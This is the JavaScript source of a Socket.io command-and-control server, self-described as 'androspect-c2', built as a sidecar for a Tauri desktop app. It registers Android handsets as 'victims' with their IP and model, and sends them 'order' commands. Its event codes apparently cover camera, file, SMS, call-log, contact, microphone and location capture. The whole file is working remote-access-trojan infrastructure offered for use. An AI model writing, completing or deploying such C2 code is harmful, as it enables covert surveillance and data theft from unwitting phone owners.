// Androspect Socket.io Sidecar
// Exact protocol compatibility with Androspect Android client
// This runs as a Node.js sidecar process managed by Tauri

const http = require('http');
const { Server } = require('socket.io');

// Read port from command line args or stdin
const port = parseInt(process.argv[2], 10) || 42474;

// HTTP server with health-check endpoint for connectivity validation
const httpServer = http.createServer((req, res) => {
  // Never intercept Socket.io engine requests!
  if (req.url && req.url.startsWith('/socket.io')) {
    return;
  }

  res.writeHead(200, {
    'Content-Type': 'application/json',
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
  });
  res.end(JSON.stringify({
    status: 'online',
    service: 'androspect-c2',
    port: port,
    time: Date.now(),
  }));
});

const io = new Server(httpServer, {
  allowEIO3: true, // Backward compatibility with socket.io v1/v2 clients
  cors: {
    origin: '*',
    methods: ['GET', 'POST'],
  },
  pingTimeout: 60000,
  pingInterval: 25000,
});

// Event codes - identical to Androspect Constants.js
const EVENTS = ['x0000ca', 'x0000fm', 'x0000sm', 'x0000cl', 'x0000cn', 'x0000mc', 'x0000lm'];
const ORDER = 'order';

// Track connected sockets by device ID
const sockets = {};

// Log to stdout as JSON (Tauri reads this)
function emit(data) {
  process.stdout.write(JSON.stringify(data) + '\n');
}

// Bind to 0.0.0.0 to ensure receiver listens on all IPv4 interfaces
httpServer.listen(port, '0.0.0.0', () => {
  emit({ event: 'server_started', port: port, host: '0.0.0.0' });
});

io.on('connection', (socket) => {
  const query = socket.handshake.query || {};
  const reqSocket = socket.request.socket || socket.request.connection || {};
  const id = query.id || socket.id;

  const rawRemote = reqSocket.remoteAddress || socket.handshake.address || '';
  const ip = rawRemote.includes(':')
    ? rawRemote.substring(rawRemote.lastIndexOf(':') + 1)
    : (rawRemote || '127.0.0.1');
  const remotePort = reqSocket.remotePort || 0;

  // Store socket reference
  sockets[id] = socket;

  // Notify Tauri about new victim (same data as Androspect main.js)
  emit({
    event: 'victim_connect',
    id: id,
    ip: ip,
    port: remotePort,
    manf: query.manf || 'Unknown',
    model: query.model || 'Unknown',
    release: query.release || 'Unknown',
  });

  // Relay device responses back to Tauri
  EVENTS.forEach((evt) => {
    socket.on(evt, (data) => {
      emit({
        event: evt,
        source: id,
        data: data,
      });
    });
  });

  // Handle disconnection
  socket.on('disconnect', () => {
    delete sockets[id];
    emit({
      event: 'victim_disconnect',
      id: id,
    });
  });
});

// Read commands from Tauri via stdin
let inputBuffer = '';
process.stdin.setEncoding('utf8');
process.stdin.on('data', (chunk) => {
  inputBuffer += chunk;
  const lines = inputBuffer.split('\n');
  inputBuffer = lines.pop(); // Keep incomplete line in buffer

  lines.forEach((line) => {
    if (!line.trim()) return;
    try {
      const cmd = JSON.parse(line);

      if (cmd.action === 'stop') {
        io.close();
        process.exit(0);
      }

      // Forward order to specific device
      if (cmd.target && sockets[cmd.target]) {
        if (cmd.event === ORDER) {
          sockets[cmd.target].emit(ORDER, cmd.data);
        } else {
          sockets[cmd.target].emit(cmd.event, cmd.data);
        }
      }
    } catch (e) {
      emit({ event: 'error', message: 'Invalid command: ' + e.message });
    }
  });
});

// Handle uncaught exceptions
process.on('uncaughtException', (error) => {
  if (error.code === 'EADDRINUSE') {
    emit({ event: 'error', message: 'Address already in use: port ' + port });
  } else {
    emit({ event: 'error', message: error.message });
  }
});

process.on('SIGINT', () => {
  io.close();
  process.exit(0);
});
